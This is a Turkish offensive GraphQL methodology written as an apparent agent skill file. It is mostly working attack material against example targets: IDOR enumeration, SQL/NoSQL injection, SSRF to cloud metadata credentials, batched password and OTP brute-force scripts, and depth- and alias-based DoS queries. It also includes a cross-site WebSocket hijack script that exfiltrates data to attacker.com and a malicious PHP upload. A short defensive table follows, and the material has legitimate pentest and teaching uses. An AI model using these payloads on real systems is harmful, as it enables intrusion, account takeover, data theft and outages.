---
name: offensive-graphql
description: "Penetrasyon testleri ve bug bounty çalışmaları sırasında GraphQL API'lerine saldırmak için saldırgan (offensive) metodoloji. Tüm saldırı yaşam döngüsünü kapsar: uç nokta keşfi, introspection istismarı ve introspection kapalıyken kör şema yeniden yapılandırması, Relay node ID'leri ve iç içe nesne dolaşımıyla kimlik doğrulama ve yetkilendirme atlatması, değişkenler ve directive'ler üzerinden enjeksiyon, brute force ve OTP atlatması için sorgu toplama (batching), derinlik bombaları ve alias amplification ile hizmet reddi, WebSocket aboneliği ele geçirme, ayrıntılı hata mesajları ve alan öneri (field suggestion) orakları üzerinden bilgi ifşası, ve multipart GraphQL şartnamesi üzerinden dosya yükleme istismarı. InQL, graphql-cop, CrackQL, BatchQL, Altair, GraphQL Voyager ve clairvoyance için araç bazlı rehberlik içerir. …"
---

# Salırgan GraphQL

GraphQL tüm bir API yüzeyini tek bir uç noktanın ardında toplar; bu, onu web uygulaması değerlendirmelerinde yüksek değerli bir hedeftir. Her rotanın (route) ayrı bir kaynağa karşılık geldiği REST'in aksine, GraphQL şeması her tipi, alanı (field), mutation'ı ve subscription'ı tek bir sorgulanabilir yapıda ifşa eder. Şemaya erişimi olan veya şemayı yeniden kurabilen bir saldırgan, tek bir istismar yazmadan uygulamanın veri modelinin tam haritasına sahip olur. Bu yetenek, bir GraphQL çalışmasını somut sorgular, araç çağrıları ve zincirleme kalıplarla her aşamada sana yürütür.

## Hızlı İş Akışı

1. Uç noktayı keşfet -- yaygın yolları sondala, istemci tarafı JS paketlerini incele, WebSocket yükseltme (upgrade) başlıklarını kontrol et.
2. Uygulamayı parmak izinden tanı -- graphw00f ile motoru tanımla ve payload'ları ona göre uyarla.
3. Şemayı dök veya yeniden yapılandır -- tam introspection sorgusu; engelliyse field suggestion sondajı veya clairvoyance.
4. Saldırı yüzeyini haritala -- şemayı GraphQL Voyager veya InQL'e besle.
5. Kimlik doğrulama ve yetkilendirmeyi test et -- her sorgu ve mutation'ı token'sız, düşük yetkili ve çapraz kullanıcı token'larıyla.
6. Resolver'lar üzerinden enjeksiyon yap -- argümanlar ve değişkenler üzerinden SQL, NoSQL ve OS komut payload'ları.
7. Toplamayı (batching) istismar et -- brute force, OTP atlatması ve hız sınırı atlatması için dizi halinde işlemler.
8. Derinlik ve karmaşıklığı zorla -- iç içe sorgular, alias yelpazeleri ve döngüsel fragment'lar.
9. Subscription'ları sondala -- süresi dolmuş veya eksik token'la WebSocket, hassas akışlara abone ol.
10. Hatalar üzerinden sızdır -- ayrıntılı stack trace'ler, tip uyumsuzlukları, alan önerileri.
11. Dosya yüklemeyi test et -- aşırı boyutlu veya zararlı dosyalar için multipart GraphQL şartnamesi.
12. Zincirle ve yükselt -- bulguları, proof-of-concept sorgularıyla çok adımlı saldırı yollarına birleştir.

---

## 1 -- Uç Nokta Keşfi ve Parmak İzi

Küçük bir sorgu gövdesiyle yaygın yolları sondala. Bir `__typename` yanıtı canlı bir GraphQL uç noktasını doğrular.

```bash
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{__typename}"}' | jq .
```

Sondalanacak yollar: `/graphql`, `/graphiql`, `/v1/graphql`, `/v2/graphql`, `/api/graphql`, `/graphql/console`, `/playground`, `/explorer`, `/query`. Bazı sunucular GET isteklerini kabul eder:

```bash
curl -s "https://target.com/graphql?query=\{__typename\}"
```

Varsayılan davranışları belirlemek (introspection durumu, hata formatı, toplama sözdizimi) için uygulamayı parmak izinden tanı:

```bash
python3 graphw00f.py -t https://target.com/graphql
```

Tek geçişli bir yapılandırma denetimi için graphql-cop çalıştır -- introspection durumunu, field suggestion sızıntılarını, GET temelli sorgu kabulünü (CSRF riski) ve kısıtlanmamış toplamayı raporlar:

```bash
python3 graphql-cop.py -t https://target.com/graphql
```

---

## 2 -- Introspection ve Kör Şema Yeniden Yapılandırması

### Tam Introspection Dökümü

Introspection açıksa tüm şemayı tek bir istekte çek. Bu, en değerli tek keşif adımıdır.

```graphql
query FullIntrospection {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      kind name description
      fields(includeDeprecated: true) {
        name args { name type { ...T } defaultValue } type { ...T }
      }
      inputFields { name type { ...T } defaultValue }
      interfaces { ...T }
      enumValues(includeDeprecated: true) { name description }
      possibleTypes { ...T }
    }
    directives { name description locations args { name type { ...T } } }
  }
}
fragment T on __Type {
  kind name ofType { kind name ofType { kind name ofType { kind name } } }
}
```

Sonucu görsel keşif için GraphQL Voyager'a doldur veya Burp Suite'te InQL'i yükle -- schema'yı ayrıştırır ve her alan ve mutation için tekil sorgular üretir.

### Hedefli __type Sorguları

Tam introspection kapalı ama `__type` araması hâlâ çalışıyor olabilir (sunucunun `__schema`'yı engelleyip `__type`'ı unuttuğu tipik yanlış yapılandırma):

```graphql
query { __type(name: "User") { name fields { name type { name kind } } } }
```

### Kapalı Introspection'u Atlatma

**Alan öneri orakları (field suggestion oracle).** Çoğu motor, olmayan bir alan sorguladığında "Did you mean..." döndürür. Makul adlar gönderip önerileri hasat et:

```graphql
query { __typename aaa }
```

```json
{
  "errors": [{
    "message": "Cannot query field \"aaa\" on type \"Query\". Did you mean \"user\", \"users\", \"admin\"?"
  }]
}
```

Bunu clairvoyance ile otomatikleştir; bir sözcük listesini yineler, önerileri toplar ve yeniden yapılandırılmış bir şema arar:

```bash
python3 clairvoyance.py -t https://target.com/graphql -w wordlist.txt -o schema.json
```

**Apollo Sandbox.** Hedef Apollo Server v3+ çalıştırıyorsa, uç noktaya bir tarayıcıdan gir. Apollo Sandbox, üretim anahtarı kapalı olsa bile introspection'ı istemci tarafında yapar. Sunucu kayıtlıysa Apollo Studio explorer'ı da kontrol et.

**İstemci tarafı paketler.** Sorgu dizgelerini, fragment tanımlarını ve tip adlarını JS dosyalarında ara:

```bash
curl -s https://target.com/static/js/main.js | grep -oP '(query|mutation|fragment)\s+\w+'
```

---

## 3 -- Kimlik Doğrulama ve Yetkilendirme Atlatması

Yetkilendirme hataları her yerde bulunur; çünkü geliştiricilerin her resolver'da alan bazlı kontrolleri elle uygulaması gerekir. İç içe bir alandaki tek eksik kontrol tüm nesne grafiğini ifşa edebilir.

### Relay Node ID'leri ile IDOR

Relay, herhangi bir nesneyi opak bir base64-kodlu ID (`Type:numericID`) ile çözen global bir `node` arayüzünü ifşa eder:

```bash
echo -n "VXNlcjoxMjM=" | base64 -d   # Output: User:123
```

Diğer kullanıcılar için ID üret (forge et) ve node arayüzü üzerinden sorgula:

```graphql
query {
  node(id: "VXNlcjoxMjQ=") {
    ... on User { id email role ssn }
  }
}
```

Sıralı numaralandır:

```bash
for i in $(seq 1 100); do
  id=$(echo -n "User:$i" | base64)
  curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
    -d "{\"query\":\"{ node(id: \\\"$id\\\") { ... on User { id email role } } }\"}"
done
```

### İç İçe Nesne Yetkilendirme Boşlukları

Üst düzey sorguda uygulanan yetkilendirme sık sık iç içe ilişkilere taşınmaz. Kendi Order'ınına eriş, sonra `customer` alanının başka bir kullanıcının verisine dolaşıp dolaşmadığını kontrol et:

```graphql
query {
  myOrders {
    id
    customer { id email paymentMethods { cardNumber expirationDate } }
  }
}
```

`myOrders` resolver'ı senin ID'ne göre filtreler ama Order üzerindeki `customer` resolver'ı, ilişkili kullanıcıyı sahiplik kontrolü yapmadan eager yükleyebilir.

### Relay Sayfalama ve İmleç (Cursor) Manipülasyonu

Opak imleçleri (çoğu zaman bir negahın (offset) base64'ü) çöz ve değeri kurcala. İmleç `cursor:999`'a çözülüyorsa, baştan kayıtlara erişmek için `cursor:0` yap:

```graphql
query {
  users(first: 10, after: "Y3Vyc29yOjA=") {
    edges { node { id email } cursor }
    pageInfo { hasNextPage endCursor }
  }
}
```

### Mutation Yetkilendirmesi

Durumu değiştiren her mutation'ı, token'sız, düşük yetkili token'lar ve çapraz kiracı (cross-tenant) token'larla test et:

```graphql
mutation { updateUser(id: "OTHER_USER_ID", input: { role: "ADMIN" }) { id role } }
mutation { deleteAccount(userId: "OTHER_USER_ID") { success } }
```

---

## 4 -- Resolver'lar Üzerinden Enjeksiyon

Değişkenler ve argümanlar doğrudan resolver fonksiyonlarına akar. Resolver'larda dizge bitiştirme klasik enjeksiyon vektörleri yaratır.

### Değişkenler Üzerinden SQL Enjeksiyonu

```graphql
query GetUser($name: String!) { user(name: $name) { id email } }
```

```json
{"name": "admin' OR 1=1 --"}
```

UNION temelli enjeksiyonla yükselt:

```json
{"name": "' UNION SELECT username, password FROM admin_users --"}
```

### NoSQL Enjeksiyonu

MongoDB tabanlı resolver'lar için:

```json
{"filter": {"username": {"$ne": ""}, "password": {"$ne": ""}}}
```

Zaman temelli tespit:

```graphql
query { search(filter: "{\"$where\": \"sleep(5000)\"}") { results } }
```

### Directive Enjeksiyonu ve Sel Taşkını

Directive seli -- tek bir alana binlerce `@include(if: true)` directive'i eklenmesi -- ayrıştırıcıları çökertir (async-graphql'de CVE-2024-47614):

```graphql
query { __typename @include(if: true) @include(if: true) @include(if: true) ... }
```

10.000 directive'li bir payload'ı programatik üret. Özel `@auth` veya `@constraint` directive'leri de, sunucu tarafı davranışı geçersiz kılabileceğin argümanlar kabul edebilir.

### Resolver Argümanları Üzerinden SSRF

Bir mutation URL argümanı kabul ediyorsa (webhook'lar, avatarlar, içe aktarmalar), SSRF'i test et:

```graphql
mutation { setAvatar(url: "http://169.254.169.254/latest/meta-data/iam/security-credentials/") { success } }
```

---

## 5 -- Toplama Saldırıları (Batching)

GraphQL sunucuları genellikle tek HTTP isteğinde işlemler dizisi kabul eder. Arka uç hız sınırlayıcıları sık sık HTTP isteklerini, batch içindeki tekil işlemleri değil, sayar; bu, güçlü atlatma saldırılarını mümkün kılar.

### Kimlik Bilgisi Brute Force

```json
[
  {"query": "mutation { login(user: \"admin\", pass: \"password1\") { token } }"},
  {"query": "mutation { login(user: \"admin\", pass: \"password2\") { token } }"},
  {"query": "mutation { login(user: \"admin\", pass: \"password3\") { token } }"}
]
```

Tek bir HTTP isteği yüzlerce giriş denemesi taşır. Hız sınırlayıcı tek bir istek görür.

### OTP / 2FA Atlatması

Olası tüm 4 haneli OTP değerlerini adresler halinde toplulaştır:

```python
import requests

ops = [{"query": f'mutation {{ verifyOTP(code: "{str(c).zfill(4)}") {{ success token }} }}'}
       for c in range(10000)]
for i in range(0, len(ops), 500):
    r = requests.post("https://target.com/graphql", json=ops[i:i+500],
                      headers={"Authorization": "Bearer <session_token>"})
    for idx, res in enumerate(r.json()):
        if res.get("data", {}).get("verifyOTP", {}).get("success"):
            print(f"Valid OTP: {str(i + idx).zfill(4)}")
```

### Alias Temelli Toplama

Bazı sunucular dizi toplamayı reddeder fakat tek bir sorguda alias temelli toplamayı izin:

```graphql
query {
  a1: login(user: "admin", pass: "pass1") { token }
  a2: login(user: "admin", pass: "pass2") { token }
  a3: login(user: "admin", pass: "pass3") { token }
}
```

BatchQL ve CrackQL ile otomatikleştir:

```bash
python3 batch-ql.py -e https://target.com/graphql \
  -q 'mutation { login(user: "admin", pass: "FUZZ") { token } }' -w passwords.txt
python3 CrackQL.py -t https://target.com/graphql -q query.graphql -i inputs.csv --batch-size 500
```

---

## 6 -- Hizmet Reddi (DoS)

Esnek GraphQL sorgu dili, sunucu katı maliyet kontrolleri uygulamazsa doğası gereği kaynak tükenmesine açıktır.

### Derinlik Bombası (Depth Bomb)

Döngüsel ilişkileri istismar et. User'ın `[User]` döndüren bir `friends` alanı varsa, sonsuza dek iç içe yerleştir -- her biri 100 arkadaşlı bir kullanıcı üzerinde 8 derinlik seviyesi 100^8 resolver çağrısı tetikler:

```graphql
query DepthBomb {
  users {
    friends { friends { friends { friends { friends { friends {
      id email
    } } } } } }
  }
}
```

### Alias Amplification

Aynı pahalı alanı alias'larla binlerce kez istemek. Her alias resolver'ı bağımsız çağırır:

```graphql
query {
  a1: expensiveReport(year: 2024) { data }
  a2: expensiveReport(year: 2024) { data }
  a3: expensiveReport(year: 2024) { data }
  # ... repeat 1000 times
}
```

### Döngüsel Fragment Yayılımı

Eski uygulamalar döngüsel referansları tespit edemeyebilir ve sonsuz özyinelemeye yol açar:

```graphql
fragment A on User { friends { ...B } }
fragment B on User { friends { ...A } }
query { user(id: 1) { ...A } }
```

### Adımlı Teslim (Incremental Delivery) İstismarı

Sunucu `@defer` ve `@stream` destekliyorsa bunları pahalı alt ağaçlara iliştir; bağlantıları açık tut ve hesaplamayı çoğalt:

```graphql
query {
  users(first: 1000) @stream(initialCount: 1) {
    id
    orders @defer { total items @stream(initialCount: 1) { name price } }
  }
}
```

---

## 7 -- Subscription İstismarı ve WebSocket Ele Geçirme

Subscription'lar `graphql-ws` veya daha eski `subscriptions-transport-ws` protokolü üzerinden WebSocket ile çalışır. Bu uzun ömürlü bağlantılar ayrı bir saldırı yüzeyi sunar.

### Kimliksiz Abonelik

`connection_init` payload'ında kimlik doğrulama olmadan bağlan, sonra abone ol:

```json
{"type": "connection_init", "payload": {}}
```

```json
{"id": "1", "type": "subscribe", "payload": {"query": "subscription { newOrder { id customer { email } total } }"}}
```

Sunucu connection_init'i doğrulamıyorsa, tüm yeni siparişler için gerçek zamanlı olaylar alırsın.

### Uzun Ömürlü Bağlantılarda Token Süresi

WebSocket bağlantıları ilk el sıkışmadan sonra kalıcıdır. Sunucu JWT'yi yalnızca `connection_init` sırasında doğruluyorsa, oturum ortasında süresi dolan bir token bağlantının ömrü boyunca geçerli kalır. Test için kısa ömürlü bir token'la bağlan, süresinin dolmasını bekle, sonra yeni bir subscription gönder.

### Siteler Arası WebSocket Ele Geçirme (CSWSH)

WebSocket uç noktası çerezlere dayanıyorsa ve Origin başlığını doğrulamıyorsa, onu zararlı bir sayfadan ele geçir:

```html
<script>
  var ws = new WebSocket("wss://target.com/graphql", "graphql-ws");
  ws.onopen = function() {
    ws.send(JSON.stringify({type:"connection_init",payload:{}}));
    ws.send(JSON.stringify({id:"1",type:"subscribe",
      payload:{query:"subscription { sensitiveEvent { data } }"}}));
  };
  ws.onmessage = function(e) { fetch("https://attacker.com/c?d="+btoa(e.data)); };
</script>
```

---

## 8 -- Bilgi İfşası ve Dosya Yükleme

### Ayrıntılı Hata Mesajları

GraphQL motorları hatalarda uygulama detayları döndürür. Stack trace tetiklemek için tip uyumsuz argümanlar gönder:

```json
{
  "errors": [{
    "message": "invalid input syntax for type integer: \"abc\"",
    "extensions": {
      "exception": {
        "stacktrace": [
          "Error: invalid input syntax for type integer: \"abc\"",
          "    at /app/node_modules/pg/lib/client.js:526:17",
          "    at /app/src/resolvers/user.js:42:12"
        ]
      }
    }
  }]
}
```

Bu, veritabanı sürücüsünü (`pg` üzerinden PostgreSQL), dosya yollarını ve satır numaralarını ifşa eder.

### Şema Orakları Olarak Alan Önerileri

Introspection kapalı bile olsa, "Did you mean" yanıtlarıyla şemayı yeniden konstrükt etmek için öneklerde gez:

```text
Query field "a" -> "admin", "account"
Query field "b" -> "billing", "blog"
Query field "c" -> "customer", "config", "cart"
```

### Hasura ve Apollo'ya Özgü Sızıntılar

**Hasura** -- yönetici sırrı (admin secret) dayatılmıyorsa `x-hasura-role` ve `x-hasura-user-id` başlık enjeksiyonunu test et:

```bash
curl -s -X POST https://target.com/v1/graphql \
  -H "Content-Type: application/json" -H "x-hasura-role: admin" -H "x-hasura-user-id: 1" \
  -d '{"query": "{ users { id email password_hash } }"}'
```

**Apollo Federation** -- bir alt grafin tam SDL'si için `_service` alanını sorgula:

```graphql
query { _service { sdl } }
```

### Multipart GraphQL ile Dosya Yükleme

Multipart istek şartnamesi mutation'lar üzerinden dosya yüklemeyi mümkün kılar. Path traversal, kısıtlanmamış tipler ve aşırı boyutlu yüklemeleri test et:

```bash
curl -s -X POST https://target.com/graphql \
  -F operations='{"query":"mutation($file: Upload!) { uploadFile(file: $file) { url } }","variables":{"file":null}}' \
  -F map='{"0":["variables.file"]}' \
  -F 0=@malicious.php
```

Saldırı vektörleri: maniüle edilmiş `map` JSON yollarıyla path traversal, content-type güveni (`.php`/`.jsp` yükle ve magic byte doğrulaması olup olmadığına bak), boyut sınırı testi için çok GB'lık yüklemeler ve işlemeden önce web'den erişilebilir olabilecek öngörülebilir geçici dosya yolları.

---

## Tespit / Savunucu Görünüşü

| Saldırı Kategorisi | Tespit / Önleme |
|---|---|
| Introspection istismarı | Üretimde kapat (`introspection: false`). Sorgu loglarında `__schema` ve `__type` izle. |
| Alan öneri orakları | Önerileri kapat (Apollo: şerifi özel bir plugin ile; Yoga: `maskedErrors`). |
| Node ID'li IDOR | Her resolver'da sahiplik kontrolü dayat. Sıralı ID yerine UUID kullan. |
| İç içe yetki boşlukları | Şema düzeyinde yetkilendirme directive'leri (`@auth`, `@hasRole`). Yalnızca üst düzeyde değil, her resolver'da kontrol. |
| SQL / NoSQL enjeksiyonu | Yalnızca parametrik sorgular. Kullanıcı girdisini asla bitiştirme. |
| Toplama brute force | Batch boyutunu sınırla (en fazla 5 işlem). Hız sınırlamasını HTTP istek sayısıyla değil, işlem sayısıyla yap. |
| Alias amplification | Alias sayı limiti. Sorgu maliyet analizi (graphql-query-complexity, GraphQL Armor). |
| Derinlik bombası | En fazla sorgu derinliği 7-10 (graphql-depth-limit, GraphQL Armor). |
| Subscription ele geçirme | Her `connection_init`'de kimlik doğrula, token'ları periyodik yeniden doğrula, Origin kontrolü dayat. |
| Ayrıntılı hatalar | Üretimde genel hata mesajları. Stack trace'leri ve yolları şeritle. |
| Dosya yükleme istismarı | Magic byte ile doğrula, boyut sınırı dayat, web kökü dışında sakla, görselleri yeniden kodla. |
| CSRF | `Content-Type: application/json` zorunlu kıl. GET temelli mutation'ları reddet. Origin'i doğrula. |

Önemli sertleştirme araçları: **GraphQL Armor** (Apollo/Yoga/Envelop için derinlik, alias, maliyet, karakter limitleri), **persisted queries** (bilinen işlemler allowlist ile; imza dayatmalı APQ ile ad-hoc sorguları reddet) ve URL parametrelerine değil JSON gövdelerini ayrıştırıp `query` alanını inceleyen WAF kuralları.

---

## Çalışma Dökümü (Cheatsheet)

```text
RECON
  Endpoint discovery       curl POST /graphql, /v1/graphql, /api/graphql with {__typename}
  Fingerprint              graphw00f -t <url>
  Introspection dump       Full __schema query via Altair or InQL
  Config audit             graphql-cop -t <url>
  Visualize schema         Introspection JSON into GraphQL Voyager

BLIND SCHEMA RECOVERY
  Field suggestions        Query invalid fields, collect "Did you mean" responses
  Automated recovery       clairvoyance -t <url> -w wordlist.txt
  Client bundles           grep -oP '(query|mutation|fragment)\s+\w+' main.js
  Apollo sandbox           Navigate to endpoint in browser

AUTH TESTING
  No-auth access           Replay every query/mutation without Authorization header
  Horizontal IDOR          Decode Relay node IDs, substitute other user IDs
  Vertical escalation      Test admin mutations with low-privilege tokens
  Nested traversal         Follow relationships to reach unauthorized objects
  Cursor manipulation      Decode Relay cursors, modify offset values

INJECTION
  SQLi via variables       {"name": "admin' OR 1=1 --"}
  NoSQL injection          {"filter": {"$ne": ""}}
  SSRF via URL args        Point URL fields at 169.254.169.254
  Directive flooding       10,000 @include(if: true) on a single field

BATCHING
  Array batching           [{"query":"mutation{login(...)}"}, ...]
  Alias batching           a1: login(...) a2: login(...) ...
  OTP exhaustion           Batch all 4-6 digit codes in chunks of 500
  Tools                    CrackQL, BatchQL

DoS
  Depth bomb               Nest circular relationships 8+ levels
  Alias amplification      1000+ aliases on an expensive resolver
  Fragment cycle           Circular fragment spreads (A -> B -> A)
  Incremental delivery     @defer/@stream on expensive subtrees

SUBSCRIPTIONS
  No-auth subscribe        connection_init with empty payload
  Token expiry test        Connect, wait for JWT expiry, send new subscription
  CSWSH                    Cross-site WebSocket hijack via malicious page

FILE UPLOAD
  Multipart spec           -F operations=... -F map=... -F 0=@file
  Path traversal           Manipulate map JSON paths
  Type bypass              Upload executable with benign Content-Type

INFO DISCLOSURE
  Verbose errors           Type-mismatched arguments, observe stack traces
  Federation SDL           { _service { sdl } }
  Hasura headers           x-hasura-role: admin without admin secret
```

---

## Önemli Kaynaklar

- GraphQL specification: https://spec.graphql.org/
- GraphQL multipart request spec: https://github.com/jaydenseric/graphql-multipart-request-spec
- InQL (Burp extension): https://github.com/doyensec/inql
- graphql-cop (security auditor): https://github.com/dolevf/graphql-cop
- CrackQL (batching/brute force): https://github.com/nicholasaleks/CrackQL
- BatchQL (batch query tool): https://github.com/assetnote/batchql
- clairvoyance (schema reconstruction): https://github.com/nikitastupin/clairvoyance
- graphw00f (fingerprinting): https://github.com/dolevf/graphw00f
- GraphQL Voyager (visualization): https://graphql-kit.com/graphql-voyager/
- Altair GraphQL Client: https://altairgraphql.dev/
- GraphQL Armor (hardening): https://github.com/Escape-Technologies/graphql-armor
- OWASP GraphQL Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html
- HackTricks GraphQL: https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/graphql.html
- Damn Vulnerable GraphQL Application: https://github.com/dolevf/Damn-Vulnerable-GraphQL-Application
